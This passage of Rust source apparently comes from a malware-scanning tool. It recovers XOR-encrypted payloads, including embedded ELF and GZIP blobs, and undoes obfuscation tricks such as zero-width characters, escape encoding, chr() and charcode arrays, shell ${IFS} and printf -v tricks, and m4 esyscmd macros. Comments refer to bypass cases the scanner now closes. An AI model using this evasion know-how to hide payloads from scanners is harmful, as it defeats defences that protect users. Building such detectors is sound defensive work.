                    let num: f64 = ch
                        .iter()
                        .filter(|&&c| c > 1)
                        .map(|&c| (c as f64) * ((c - 1) as f64))
                        .sum();
                    ioc_sum += num / ((nr as f64) * ((nr - 1) as f64));
                }
            }
            if let Some(slot) = ioc_vals.get_mut(klen) {
                *slot = ioc_sum / (klen as f64);
            }
        }

        let mut cands: Vec<(usize, f64)> = Vec::new();
        for klen in 2..=max_klen {
            let v = ioc_vals.get(klen).copied().unwrap_or(0.0);
            if v < 0.015 {
                continue;
            }
            if ioc1 >= 0.028 && ioc1 >= v * 0.80 {
                continue;
            }
            let mut is_harmonic = false;
            let mut d = 2usize;
            while d * 2 <= klen {
                if klen.is_multiple_of(d) {
                    let dv = ioc_vals.get(d).copied().unwrap_or(0.0);
                    if dv >= v * 0.78 && dv >= 0.018 {
                        is_harmonic = true;
                        break;
                    }
                }
                d += 1;
            }
            if !is_harmonic {
                cands.push((klen, v));
            }
        }
        cands.sort_by(|a, b| b.1.total_cmp(&a.1));

        for (klen, _) in cands.into_iter().take(6) {
            let mut key_ascii = vec![0u8; klen];
            let mut key_elf = vec![0u8; klen];
            for r in 0..klen {
                let mut ch = [0u32; 256];
                let mut max_c = 0u32;
                let mut mode_b = 0u8;
                let mut idx = r;
                while let Some(&bv) = sample.get(idx) {
                    if let Some(c) = ch.get_mut(bv as usize) {
                        *c += 1;
                        if *c > max_c {
                            max_c = *c;
                            mode_b = bv;
                        }
                    }
                    idx += klen;
                }
                if let Some(slot) = key_elf.get_mut(r) {
                    *slot = mode_b;
                }
                let mut best_col_w = -1e18f64;
                let mut best_kb = 0u8;
                for k in 0u8..=255 {
                    let mut ws = 0.0f64;
                    for (b, &cnt) in ch.iter().enumerate() {
                        if cnt > 0 {
                            ws += (cnt as f64) * w.get(b ^ (k as usize)).copied().unwrap_or(-6.0);
                        }
                    }
                    if ws > best_col_w {
                        best_col_w = ws;
                        best_kb = k;
                    }
                }
                if let Some(slot) = key_ascii.get_mut(r) {
                    *slot = best_kb;
                }
            }

            let first_a = key_ascii.first().copied().unwrap_or(0);
            if !key_ascii.iter().all(|&b| b == 0) && !key_ascii.iter().all(|&b| b == first_a) {
                let dec_s = xor_repeat(sample, &key_ascii);
                if accept_recovered_text(&dec_s) {
                    let full = xor_repeat(blob.get(..full_text_cap).unwrap_or(blob), &key_ascii);
                    let kh: String = key_ascii.iter().take(8).map(|b| format!("{b:02x}")).collect();
                    return Some(RawCryptHit {
                        tag: format!("raw_xor_mb{klen}_0x{kh}"),
                        is_binary_reentry: false,
                        decrypted: full,
                    });
                }
            }

            if slen >= 64 {
                let first_e = key_elf.first().copied().unwrap_or(0);
                if !key_elf.iter().all(|&b| b == 0) && !key_elf.iter().all(|&b| b == first_e) {
                    let dec_s = xor_repeat(sample, &key_elf);
                    if validate_recovered_elf_strict(&dec_s) {
                        let full = xor_repeat(blob.get(..full_bin_cap).unwrap_or(blob), &key_elf);
                        let kh: String = key_elf.iter().take(8).map(|b| format!("{b:02x}")).collect();
                        return Some(RawCryptHit {
                            tag: format!("raw_xor_mb{klen}_elf_0x{kh}"),
                            is_binary_reentry: true,
                            decrypted: full,
                        });
                    }
                }
            }
        }
    }

    // 6. Low-IoC Known-Plaintext Binary Magic-Anchor Recovery (ELF64/32 2..=16B, GZIP 2..=8B)
    // Closes high-entropy/low-null multi-byte XOR payloads like BYP3-02c and BYP3-02d in O(1)!
    if slen >= 52 {
        const ELF_IDENTS: &[[u8; 16]] = &[
            [0x7F, b'E', b'L', b'F', 2, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0],
            [0x7F, b'E', b'L', b'F', 1, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0],
        ];
        for ident in ELF_IDENTS {
            for klen in 2usize..=16 {
                let mut kcand = Vec::with_capacity(klen);
                for r in 0..klen {
                    let (Some(&sb), Some(&ib)) = (sample.get(r), ident.get(r)) else {
                        break;
                    };
                    kcand.push(sb ^ ib);
                }
                if kcand.len() != klen {
                    continue;
                }
                let k0 = kcand.first().copied().unwrap_or(0);
                if kcand.iter().all(|&b| b == 0) || kcand.iter().all(|&b| b == k0) {
                    continue;
                }
                let ident_ok = (klen..16).all(|i| {
                    sample
                        .get(i)
                        .zip(ident.get(i))
                        .zip(kcand.get(i % klen))
                        .is_some_and(|((&sb, &ib), &kb)| (sb ^ kb) == ib)
                });
                if !ident_ok {
                    continue;
                }
                let eh_len = if ident[4] == 2 { 64 } else { 52 };
                if let Some(eh_raw) = sample.get(..eh_len) {
                    let eh_dec = xor_repeat(eh_raw, &kcand);
                    if validate_recovered_elf_strict(&eh_dec) {
                        let full = xor_repeat(blob.get(..full_bin_cap).unwrap_or(blob), &kcand);
                        let kh: String = kcand.iter().take(8).map(|b| format!("{b:02x}")).collect();
                        return Some(RawCryptHit {
                            tag: format!("raw_xor_mb{klen}_elf_0x{kh}"),
                            is_binary_reentry: true,
                            decrypted: full,
                        });
                    }
                }
            }
        }
    }

    if slen >= 32 {
        const GZ_HDR: [u8; 8] = [0x1F, 0x8B, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00];
        for klen in 2usize..=8 {
            let mut kcand = Vec::with_capacity(klen);
            for r in 0..klen {
                let (Some(&sb), Some(&gb)) = (sample.get(r), GZ_HDR.get(r)) else {
                    break;
                };
                kcand.push(sb ^ gb);
            }
            if kcand.len() != klen {
                continue;
            }
            let k0 = kcand.first().copied().unwrap_or(0);
            if kcand.iter().all(|&b| b == 0) || kcand.iter().all(|&b| b == k0) {
                continue;
            }
            let hdr_ok = (klen..8).all(|i| {
                sample
                    .get(i)
                    .zip(GZ_HDR.get(i))
                    .zip(kcand.get(i % klen))
                    .is_some_and(|((&sb, &gb), &kb)| (sb ^ kb) == gb)
            });
            if !hdr_ok {
                continue;
            }
            let xfl = sample.get(8).copied().unwrap_or(0) ^ kcand.get(8 % klen).copied().unwrap_or(0);
            let osb = sample.get(9).copied().unwrap_or(0) ^ kcand.get(9 % klen).copied().unwrap_or(0);
            let b10 = sample.get(10).copied().unwrap_or(0) ^ kcand.get(10 % klen).copied().unwrap_or(0);
            let btype = (b10 >> 1) & 3;
            if matches!(xfl, 0 | 2 | 4) && matches!(osb, 0 | 3 | 255) && matches!(btype, 1 | 2) {
                let full = xor_repeat(blob.get(..full_bin_cap).unwrap_or(blob), &kcand);
                if validate_recovered_gzip_strict(&full) {
                    let kh: String = kcand.iter().take(8).map(|b| format!("{b:02x}")).collect();
                    return Some(RawCryptHit {
                        tag: format!("raw_xor_mb{klen}_gzip_0x{kh}"),
                        is_binary_reentry: true,
                        decrypted: full,
                    });
                }
            }
        }
    }

    None
}
// ---------------------------------------------------------------------------
fn parse_int_list(raw: &str) -> Option<Vec<u8>> {
    let mut out = Vec::new();
    for tok in raw.split(',') {
        let t = tok.trim();
        if t.is_empty() {
            continue;
        }
        let val = if let Some(hx) = t.strip_prefix("0x").or_else(|| t.strip_prefix("0X")) {
            u32::from_str_radix(hx, 16).ok()?
        } else {
            t.parse::<u32>().ok()?
        };
        if val > 255 {
            return None;
        }
        out.push(val as u8);
        if out.len() >= MAX_INT_ARRAY_LEN {
            break;
        }
    }
    if out.len() >= 8 {
        Some(out)
    } else {
        None
    }
}

/// Fast single-pass zero-regex `\xHH` and `\NNN` unescaper using `memchr` (~50x faster than regex replace_all!).
fn unescape_c_escapes(s: &str) -> (String, usize) {
    let bytes = s.as_bytes();
    let n = bytes.len();
    if memchr::memchr(b'\\', bytes).is_none() {
        return (s.to_string(), 0);
    }
    let mut out: Vec<u8> = Vec::with_capacity(n);
    let mut count = 0usize;
    let mut i = 0usize;
    while let Some(rem) = bytes.get(i..) {
        if rem.is_empty() {
            break;
        }
        let Some(rel) = memchr::memchr(b'\\', rem) else {
            out.extend_from_slice(rem);
            break;
        };
        let bs = i + rel;
        if let Some(seg) = rem.get(..rel) {
            out.extend_from_slice(seg);
        }
        match bytes.get(bs..bs + 4) {
            Some(&[b'\\', b'x', h1, h2]) => {
                if let (Some(hi), Some(lo)) = (hex_nibble(h1), hex_nibble(h2)) {
                    let v = (hi << 4) | lo;
                    if (9..=126).contains(&v) {
                        if (0x20..=0x7E).contains(&v) {
                            count += 1;
                        }
                        out.push(v);
                        i = bs + 4;
                        continue;
                    }
                }
            }
            Some(&[b'\\', o1 @ b'0'..=b'3', o2 @ b'0'..=b'7', o3 @ b'0'..=b'7']) => {
                let v = ((o1 - b'0') << 6) | ((o2 - b'0') << 3) | (o3 - b'0');
                if (9..=126).contains(&v) {
                    if (0x20..=0x7E).contains(&v) {
                        count += 1;
                    }
                    out.push(v);
                    i = bs + 4;
                    continue;
                }
            }
            _ => {}
        }
        out.push(b'\\');
        i = bs + 1;
    }
    if count == 0 && out.len() == n {
        (s.to_string(), 0)
    } else {
        (String::from_utf8_lossy(&out).into_owned(), count)
    }
}

/// Fast single-pass zero-regex string concatenation folder (`' + '` / `" + "`).
fn fold_quote_concat_fast(s: &str, quote: u8) -> String {
    let b = s.as_bytes();
    let n = b.len();
    let mut out = Vec::with_capacity(n);
    let mut i = 0usize;
    let mut changed = false;
    while let Some(rem) = b.get(i..) {
        if rem.is_empty() {
            break;
        }
        let Some(rel) = memchr::memchr(quote, rem) else {
            out.extend_from_slice(rem);
            break;
        };
        let q = i + rel;
        if let Some(seg) = rem.get(..rel) {
            out.extend_from_slice(seg);
        }
        let mut p = q + 1;
        let mut ws1 = 0usize;
        while ws1 < 8 && b.get(p).is_some_and(u8::is_ascii_whitespace) {
            p += 1;
            ws1 += 1;
        }
        if b.get(p) == Some(&b'+') {
            p += 1;
            let mut ws2 = 0usize;
            while ws2 < 8 && b.get(p).is_some_and(u8::is_ascii_whitespace) {
                p += 1;
                ws2 += 1;
            }
            if b.get(p) == Some(&quote) {
                changed = true;
                i = p + 1;
                continue;
            }
        }
        out.push(quote);
        i = q + 1;
    }
    if changed {
        String::from_utf8_lossy(&out).into_owned()
    } else {
        s.to_string()
    }
}

fn fold_chr_runs(text: &str) -> (String, usize) {
    if !text.contains("chr(") {
        return (text.to_string(), 0);
    }
    let matches: Vec<(usize, usize, u8)> = rx()
        .re_chr_call
        .captures_iter(text)
        .take(1024)
        .filter_map(|c| {
            let full = c.get(0)?;
            let inner = c.get(1)?.as_str();
            let v = if let Some(hx) = inner.strip_prefix("0x").or_else(|| inner.strip_prefix("0X")) {
                u8::from_str_radix(hx, 16).ok()?
            } else {
                inner.parse::<u8>().ok()?
            };
            Some((full.start(), full.end(), v))
        })
        .collect();
    if matches.len() < 2 {
        return (text.to_string(), 0);
    }

    let mut out = String::with_capacity(text.len());
    let mut last = 0usize;
    let mut replaced = 0usize;
    let mut i = 0usize;
    while let Some(&(run_start, mut run_end, first_byte)) = matches.get(i) {
        let mut chars = Vec::new();
        if (9..=126).contains(&first_byte) {
            chars.push(first_byte as char);
        }
        let mut j = i + 1;
        while chars.len() < 512 {
            let Some(&(next_start, next_end, next_byte)) = matches.get(j) else {
                break;
            };
            let gap = text.get(run_end..next_start).unwrap_or("");
            if gap.trim() == "+" && (9..=126).contains(&next_byte) {
                chars.push(next_byte as char);
                run_end = next_end;
                j += 1;
            } else {
                break;
            }
        }
        if chars.len() >= 2 {
            if let Some(prefix) = text.get(last..run_start) {
                out.push_str(prefix);
            }
            out.push('\'');
            for ch in &chars {
                out.push(*ch);
            }
            out.push('\'');
            last = run_end;
            replaced += chars.len();
            i = j;
        } else {
            i += 1;
        }
    }
    if replaced == 0 {
        return (text.to_string(), 0);
    }
    out.push_str(&text[last..]);
    (out, replaced)
}

fn strip_adjacent_empty_quotes(s: &str) -> String {
    if !s.contains("''") && !s.contains("\"\"") {
        return s.to_string();
    }
    let bytes = s.as_bytes();
    let n = bytes.len();
    let mut out = Vec::with_capacity(n);
    let mut i = 0usize;
    let is_id = |b: u8| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'.' | b'/' | b':' | b'-');
    while let Some(&cur) = bytes.get(i) {
        if i > 0
            && matches!(bytes.get(i..i + 2), Some(b"''" | b"\"\""))
            && bytes.get(i - 1).is_some_and(|&b| is_id(b))
            && bytes.get(i + 2).is_some_and(|&b| is_id(b))
        {
            i += 2;
            continue;
        }
        out.push(cur);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

fn strip_zw_and_check(text: &str) -> (String, usize, bool) {
    if text.is_ascii() {
        return (text.to_string(), 0, false);
    }
    let is_zw = |c: char| {
        matches!(
            c as u32,
            0x200B..=0x200F | 0x202A..=0x202E | 0x2060..=0x2064 | 0x2066..=0x2069 | 0xFEFF
        )
    };
    let is_bidi = |c: char| matches!(c as u32, 0x202A..=0x202E | 0x2066..=0x2069);

    let mut out = String::with_capacity(text.len());
    let mut removed = 0usize;
    let mut has_bidi = false;
    let mut has_ascii_adj = false;
    let chars: Vec<char> = text.chars().collect();
    for (idx, &ch) in chars.iter().enumerate() {
        if is_zw(ch) {
            if idx == 0 && ch == '\u{FEFF}' {
                continue; // ignore single leading UTF-8 BOM
            }
            removed += 1;
            if is_bidi(ch) {
                has_bidi = true;
            } else {
                let prev_a = idx
                    .checked_sub(1)
                    .and_then(|p| chars.get(p))
                    .is_some_and(|&c| (0x21..=0x7E).contains(&(c as u32)));
                let next_a = chars
                    .get(idx + 1)
                    .is_some_and(|&c| (0x21..=0x7E).contains(&(c as u32)));
                if prev_a || next_a {
                    has_ascii_adj = true;
                }
            }
        } else {
            out.push(ch);
        }
    }
    (out, removed, has_bidi || has_ascii_adj)
}

fn eval_shell_printf_and_vars(text: &str) -> Option<(String, bool)> {
    let has_printf_v = text.contains("printf -v");
    let has_shell_markers = text.contains('$') || has_printf_v;
    if !has_shell_markers || text.len() > 65536 {
        return None;
    }
    let mut env: HashMap<String, String> = HashMap::new();

    // 1. Standard var=value assignments
    if text.contains('=') {
        for cap in rx().re_shell_assign.captures_iter(text) {
            if env.len() >= MAX_SHELL_VARS {
                break;
            }
            let k = cap.get(1).map(|m| m.as_str()).unwrap_or("");
            let v = cap
                .get(2)
                .or_else(|| cap.get(3))
                .or_else(|| cap.get(4))
                .map(|m| m.as_str())
                .unwrap_or("");
            if !k.is_empty() {
                env.insert(k.to_string(), v.to_string());
            }
        }
    }

    // 2. Bash `printf -v <var> '<fmt>' [args...]` static evaluation (Wave 2 #10 & #20!)
    let mut used_printf_v = false;
    if has_printf_v {
        for cap in rx().re_printf_v.captures_iter(text) {
            if env.len() >= MAX_SHELL_VARS {
                break;
            }
            let var_name = cap.get(1).map(|m| m.as_str()).unwrap_or("");
            let fmt_raw = cap
                .get(2)
                .or_else(|| cap.get(3))
                .map(|m| m.as_str())
                .unwrap_or("");
            let rest_args = cap.get(4).map(|m| m.as_str()).unwrap_or("").trim();
            if var_name.is_empty() || fmt_raw.is_empty() {
                continue;
            }
            let (fmt_unesc, _) = unescape_c_escapes(fmt_raw);
            let resolved_arg = resolve_printf_arg(rest_args, &env);
            let value = if fmt_unesc.contains("%s") {
                fmt_unesc.replacen("%s", &resolved_arg, 1)
            } else {
                fmt_unesc
            };
            if value.len() <= 1024 {
                env.insert(var_name.to_string(), value);
                used_printf_v = true;
            }
        }
    }

    let has_ifs = text.contains("${IFS}") || text.contains("$IFS");
    if env.is_empty() && !has_ifs {
        return None;
    }

    let step_ifs = text.replace("${IFS}", " ").replace("$IFS", " ");
    let mut out = String::with_capacity(step_ifs.len().min(MAX_SHELL_EXPAND_BYTES));
    let mut last = 0usize;
    let mut subs = 0usize;

    for cap in rx().re_shell_var_ref.captures_iter(&step_ifs) {
        let Some(full) = cap.get(0) else {
            continue;
        };
        if out.len().saturating_add(full.start() - last) >= MAX_SHELL_EXPAND_BYTES {
            break;
        }
        out.push_str(&step_ifs[last..full.start()]);
        last = full.end();

        let vname = cap.get(1).or_else(|| cap.get(2)).map(|m| m.as_str()).unwrap_or("");
        if subs < 512 {
            if let Some(val) = env.get(vname) {
                if out.len().saturating_add(val.len()) <= MAX_SHELL_EXPAND_BYTES {
                    out.push_str(val);
                    subs += 1;
                    continue;
                }
            }
        }
        out.push_str(full.as_str());
    }
    if last < step_ifs.len() && out.len() < MAX_SHELL_EXPAND_BYTES {
        let rem = MAX_SHELL_EXPAND_BYTES - out.len();
        let tail = &step_ifs[last..];
        let take = floor_char_boundary(tail, rem.min(tail.len()));
        out.push_str(&tail[..take]);
    }

    if out != text || used_printf_v {
        Some((out, used_printf_v || subs >= 2 || has_ifs))
    } else {
        None
    }
}

fn floor_char_boundary(s: &str, mut idx: usize) -> usize {
    if idx >= s.len() {
        return s.len();
    }
    while idx > 0 && !s.is_char_boundary(idx) {
        idx -= 1;
    }
    idx
}

fn resolve_printf_arg(rest: &str, env: &HashMap<String, String>) -> String {
    let trimmed = rest.trim();
    if trimmed.is_empty() {
        return String::new();
    }
    // Check command substitution with tr ROT13: "$(printf '%s' "$enc" | tr 'A-Za-z' 'N-ZA-Mn-za-m')"
    if (trimmed.contains("N-ZA-Mn-za-m") || trimmed.contains("n-za-m")) && trimmed.contains("$(") {
        for cap in rx().re_shell_var_ref.captures_iter(trimmed) {
            let vname = cap.get(1).or_else(|| cap.get(2)).map(|m| m.as_str()).unwrap_or("");
            if let Some(val) = env.get(vname) {
                return rot13_str(val);
            }
        }
    }
    // Strip outer single or double quotes
    if trimmed.len() >= 2
        && ((trimmed.starts_with('\'') && trimmed.ends_with('\''))
            || (trimmed.starts_with('"') && trimmed.ends_with('"')))
    {
        return trimmed[1..trimmed.len() - 1].to_string();
    }
    trimmed.split_whitespace().next().unwrap_or("").to_string()
}

/// Bounded static GNU m4 macro expander (`changequote` + `define` + quote stripping).
fn expand_gnu_m4_macros(text: &str) -> Option<String> {
    if text.len() > 32768
        || !text.contains("define(")
        || (!text.contains("esyscmd") && !text.contains("syscmd") && !text.contains("changequote"))
    {
        return None;
    }
    let mut q_open = "`".to_string();
    let mut q_close = "'".to_string();
    if let Some(cq_pos) = text.find("changequote(") {
        let rest = &text[cq_pos + 12..];
        if let Some(end) = rest.find(')') {
            let args = &rest[..end];
            if let Some((a, b)) = args.split_once(',') {
                let oa = a.trim().trim_matches(|c| c == '`' || c == '\'' || c == '"');
                let cb = b.trim().trim_matches(|c| c == '`' || c == '\'' || c == '"');
                if !oa.is_empty() && !cb.is_empty() && oa.len() <= 4 && cb.len() <= 4 {
                    q_open = oa.to_string();
                    q_close = cb.to_string();
                }
            }
        }
    }

    let strip_q = |s: &str, qo: &str, qc: &str| -> String {
        let mut t = s.trim();
        if t.starts_with(qo) && t.ends_with(qc) && t.len() >= qo.len() + qc.len() {
            t = &t[qo.len()..t.len() - qc.len()];
        }
        t.to_string()
    };

    let mut macros: Vec<(String, String)> = Vec::new();
    for line in text.lines() {
        if macros.len() >= 32 {
            break;
        }
        let tr = line.trim();
        if let Some(rest) = tr.strip_prefix("define(") {
            if let Some(inner) = rest.strip_suffix(')') {
                if let Some((lhs, rhs)) = inner.split_once(',') {
                    let k = strip_q(lhs, &q_open, &q_close);
                    let v = strip_q(rhs, &q_open, &q_close);
                    if !k.is_empty()
                        && k.len() <= 32
                        && k.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
                        && v.len() <= 1024
                    {
                        macros.push((k, v));
                    }
                }
            }
        }
    }
    if macros.is_empty() {
        return None;
    }

    // Substitute macros (2 passes) and strip m4 quote markers
    let mut expanded = text.to_string();
    for _ in 0..2 {
        for (k, v) in &macros {
            if expanded.len() > 32768 {
                break;
            }
            // Replace whole-token occurrences of macro name `k`
            let mut next = String::with_capacity(expanded.len());
            let bytes = expanded.as_bytes();
            let kb = k.as_bytes();
            let mut i = 0usize;
            while i < bytes.len() {
                if bytes.get(i..i + kb.len()) == Some(kb) {
                    let ok_l = i
                        .checked_sub(1)
                        .and_then(|p| bytes.get(p))
                        .is_none_or(|&b| !(b.is_ascii_alphanumeric() || b == b'_'));
                    let ok_r = bytes
                        .get(i + kb.len())
                        .is_none_or(|&b| !(b.is_ascii_alphanumeric() || b == b'_'));
                    if ok_l && ok_r {
                        next.push_str(v);
                        i += kb.len();
                        continue;
                    }
                }
                if let Some(ch) = expanded.get(i..).and_then(|s| s.chars().next()) {
                    next.push(ch);
                    i += ch.len_utf8();
                } else {
                    break;
                }
            }
            expanded = next;
        }
        expanded = expanded.replace(&q_open, "").replace(&q_close, "");
    }
    if expanded != text {
        Some(expanded)
    } else {
        None
    }
}

fn has_pct_hex_triplet(s: &str) -> bool {
    s.as_bytes().windows(9).any(|w| {
        matches!(
            w,
            [b'%', a1, a2, b'%', b1, b2, b'%', c1, c2]
                if a1.is_ascii_hexdigit()
                    && a2.is_ascii_hexdigit()
                    && b1.is_ascii_hexdigit()
                    && b2.is_ascii_hexdigit()
                    && c1.is_ascii_hexdigit()
                    && c2.is_ascii_hexdigit()
        )
    })
}

fn normalize_and_fold(
    path: &Path,
    raw: &[u8],
    signals: &mut Vec<(String, f64, String)>,
    extra_views: &mut Vec<(String, Vec<u8>)>,
    xor_candidate_blobs: &mut Vec<Vec<u8>>,
    coverage_gaps: &mut Vec<String>,
) -> Option<Vec<u8>> {
    if raw.is_empty() {
        return None;
    }
    let work: Vec<u8> = if raw.len() > MAX_NORM_INPUT_BYTES {
        if !coverage_gaps.iter().any(|g| g == "stage1:truncated") {
            coverage_gaps.push("stage1:truncated".to_string());
        }
        let half = MAX_NORM_INPUT_BYTES / 2;
        let mut v = Vec::with_capacity(MAX_NORM_INPUT_BYTES + 1);
        if let Some(head) = raw.get(..half) {
            v.extend_from_slice(head);
        }
        v.push(b'\n');
        if let Some(tail) = raw.get(raw.len().saturating_sub(half)..) {
            v.extend_from_slice(tail);
        }
        v
    } else {
        raw.to_vec()
    };

    if printable_ratio(&work) < 0.55 {
        return None;
    }
    let orig_text = String::from_utf8_lossy(&work).into_owned();

    // 1. Zero-width & BiDi stripping
    let (mut text, zw_removed, zw_susp) = strip_zw_and_check(&orig_text);
    if zw_removed > 0 && zw_susp {
        signals.push((
            "obf.zero_width_chars".to_string(),
            3.5,
            format!("Stripped {zw_removed} zero-width/BiDi invisible UTF-8 character(s)"),
        ));
    }

    // 2. Escape decoding (\xHH, \u{H+}, \uHHHH, \NNN, %HH, ANSI-C $'...')
    let mut esc_count = 0usize;
    if text.contains("\\x") || text.contains("\\0") || text.contains("\\1") || text.contains("\\2") || text.contains("\\3") {
        let (unesc, c) = unescape_c_escapes(&text);
        text = unesc;
        esc_count += c;
    }
    if text.contains("\\u{") {
        let replaced = rx().re_uni_braced.replace_all(&text, |caps: &regex::Captures<'_>| {
            if let Some(m) = caps.get(1) {
                if let Ok(v) = u32::from_str_radix(m.as_str(), 16) {
                    if (9..=126).contains(&v) {
                        if (0x20..=0x7E).contains(&v) {
                            esc_count += 1;
                        }
                        if let Some(ch) = char::from_u32(v) {
                            return ch.to_string();
                        }
                    }
                }
            }
            caps.get(0).map_or_else(String::new, |m| m.as_str().to_string())
        });
        text = replaced.into_owned();
    }
    if text.contains("\\u") {
        let replaced = rx().re_uni_4.replace_all(&text, |caps: &regex::Captures<'_>| {
            if let Some(m) = caps.get(1) {
                if let Ok(v) = u32::from_str_radix(m.as_str(), 16) {
                    if (9..=126).contains(&v) {
                        if (0x20..=0x7E).contains(&v) {
                            esc_count += 1;
                        }
                        if let Some(ch) = char::from_u32(v) {
                            return ch.to_string();
                        }
                    }
                }
            }
            caps.get(0).map_or_else(String::new, |m| m.as_str().to_string())
        });
        text = replaced.into_owned();
    }
    if text.contains('%') && has_pct_hex_triplet(&text) {
        let replaced = rx().re_pct_run.replace_all(&text, |caps: &regex::Captures<'_>| {
            let run = caps.get(0).map(|m| m.as_str()).unwrap_or("");
            let mut dec = String::with_capacity(run.len() / 3);
            let b = run.as_bytes();
            let mut i = 0;
            while let Some(&[c0, c1, c2]) = b.get(i..i + 3) {
                if c0 == b'%' {
                    if let (Some(hi), Some(lo)) = (hex_nibble(c1), hex_nibble(c2)) {
                        let v = (hi << 4) | lo;
                        if (9..=126).contains(&v) {
                            if (0x20..=0x7E).contains(&v) {
                                esc_count += 1;
                            }
                            dec.push(v as char);
                            i += 3;
                            continue;
                        }
                    }
                }
                dec.push(c0 as char);
                i += 1;
            }
            dec
        });
        text = replaced.into_owned();
    }
    if text.contains("$'") {
        let mut ansi_parts = Vec::new();
        for cap in rx().re_ansi_c.captures_iter(&text).take(32) {
            if let Some(body) = cap.get(1) {
                ansi_parts.push(body.as_str().to_string());
            }
        }
        if !ansi_parts.is_empty() {
            extra_views.push(("norm_ansi_c".to_string(), ansi_parts.join("\n").into_bytes()));
        }
    }
    if esc_count >= 6 {
        signals.push((
            "obf.escaped_payload".to_string(),
            2.5,
            format!("Decoded {esc_count} hex/unicode/octal/percent escape sequences"),
        ));
    }

    // 3. String concatenation & chr() folding (zero-regex fast byte pass!)
    if text.contains("'+") || text.contains("' +") {
        text = fold_quote_concat_fast(&text, b'\'');
    }
    if text.contains("\"+") || text.contains("\" +") {
        text = fold_quote_concat_fast(&text, b'"');
    }
    if text.contains("<?php") || text.contains("<?PHP") {
        if text.contains("'.") || text.contains("' .") {
            text = rx().re_php_dot_sq.replace_all(&text, "").into_owned();
        }
        if text.contains("\".") || text.contains("\" .") {
            text = rx().re_php_dot_dq.replace_all(&text, "").into_owned();
        }
    }
    if text.contains("''") || text.contains("\"\"") {
        let stripped_q = strip_adjacent_empty_quotes(&text);
        if stripped_q.len() != text.len() {
            text = stripped_q;
        }
    }
    let (folded_chr, _) = fold_chr_runs(&text);
    text = folded_chr;

    // 4. Universal Integer / Charcode Array Decoders (Python, JS, Lua, Perl, Ruby)
    let mut int_decoded_items: Vec<Vec<u8>> = Vec::new();
    if text.contains("bytes([")
        || text.contains("bytearray([")
        || text.contains("bytes ([")
        || text.contains("bytearray ([")
        || text.contains("bytes( [")
        || text.contains("bytearray( [")
    {
        for cap in rx().re_bytes_int.captures_iter(&text).take(16) {
            if let Some(raw_list) = cap.get(1) {
                if let Some(bytes) = parse_int_list(raw_list.as_str()) {
                    int_decoded_items.push(bytes);
                }
            }
        }
    }
    if text.contains("fromCharCode") {
        for cap in rx().re_from_char.captures_iter(&text).take(16) {
            if let Some(raw_list) = cap.get(1) {
                if let Some(bytes) = parse_int_list(raw_list.as_str()) {
                    int_decoded_items.push(bytes);
                }
            }
        }
    }
    if text.contains("string.char") {
        for cap in rx().re_lua_char.captures_iter(&text).take(16) {
            if let Some(raw_list) = cap.get(1) {
                if let Some(bytes) = parse_int_list(raw_list.as_str()) {
                    int_decoded_items.push(bytes);
                }
            }
        }
    }
    if text.contains("map") && text.contains("chr") {
        for cap in rx().re_perl_arr.captures_iter(&text).take(16) {
            if let Some(raw_list) = cap.get(1) {
                if let Some(bytes) = parse_int_list(raw_list.as_str()) {
                    int_decoded_items.push(bytes);
                }
            }
        }
    }
    if text.contains(".pack(") {
        for cap in rx().re_ruby_pack_inline.captures_iter(&text).take(16) {
            if let Some(raw_list) = cap.get(1) {
                if let Some(bytes) = parse_int_list(raw_list.as_str()) {
                    int_decoded_items.push(bytes);
                }
            }
        }
        if text.contains("pack('C*'")
            || text.contains("pack(\"C*\"")
            || text.contains("pack('c*'")
            || text.contains("pack('U*'")
        {
            for cap in rx().re_ruby_arr.captures_iter(&text).take(16) {
                if let Some(raw_list) = cap.get(1) {
                    if let Some(bytes) = parse_int_list(raw_list.as_str()) {
                        int_decoded_items.push(bytes);
                    }
                }
            }
        }
    }

    for item in int_decoded_items {
        if printable_ratio(&item) >= 0.70 {
            extra_views.push(("fold_int_array".to_string(), item));
        } else if xor_candidate_blobs.len() < MAX_XOR_BLOBS {
            xor_candidate_blobs.push(item);
        }
    }

    // 5. Static Bash Variable + `printf -v` + `${IFS}` Unwinding (skip non-shell source files fast!)
    let ext_low = path
        .extension()
        .and_then(|e| e.to_str())
        .map(|s| s.to_ascii_lowercase())
        .unwrap_or_default();
    let skip_shell_vars = matches!(
        ext_low.as_str(),
        "py" | "pyw" | "js" | "mjs" | "cjs" | "ts" | "rs" | "c" | "h" | "cpp" | "go" | "java"
            | "rb" | "lua" | "md" | "json" | "toml" | "yaml" | "yml"
    ) && !text.contains("printf -v")
        && !text.contains("${IFS}");
    if !skip_shell_vars {
        if let Some((expanded, susp_concat)) = eval_shell_printf_and_vars(&text) {
            if susp_concat {
                signals.push((
                    "obf.shell_var_concat".to_string(),
                    2.5,
                    "Unwound static shell variable / printf -v / ${IFS} obfuscation".to_string(),
                ));
            }
            extra_views.push(("fold_shell_vars".to_string(), expanded.into_bytes()));
        }
    }

    // 6. GNU m4 Static Macro Expansion (`changequote` + `define` + `esyscmd`/`syscmd`)
    if let Some(m4_exp) = expand_gnu_m4_macros(&text) {
        extra_views.push(("fold_m4_macros".to_string(), m4_exp.into_bytes()));
    }

    if text != orig_text {
        Some(text.into_bytes())
    } else {
        None
    }
}

// ---------------------------------------------------------------------------
// Codec Candidate Extraction & Recursive BFS Unwrapping
// ---------------------------------------------------------------------------
fn extract_codec_candidates(text: &str) -> Vec<(&'static str, String)> {
    let mut cands: Vec<(&'static str, String)> = Vec::new();
    let mut seen: HashSet<(&'static str, String)> = HashSet::new();
    let mut add = |kind: &'static str, tok: String| {
        if cands.len() < MAX_CANDIDATES_PER_LAYER && seen.insert((kind, tok.clone())) {
            cands.push((kind, tok));
        }
    };

    // 0. ESM data:text/javascript;base64,... URIs
    if text.contains("data:text/javascript;base64,") {
        for cap in rx().re_data_js_b64.captures_iter(text).take(8) {
            if let Some(m) = cap.get(1) {
                add("b64", m.as_str().to_string());
            }
        }
    }

    // 0b. Whole-buffer / line-wrapped pure Base64 (incl. unpadded URL-safe) or raw RFC 1924 Base85
    // Closes BYP3-02a (unpadded URL-safe B64 -> XOR), BYP3-02b (raw Base85 -> XOR), and BYP3-03b (40-col wrapped B64)
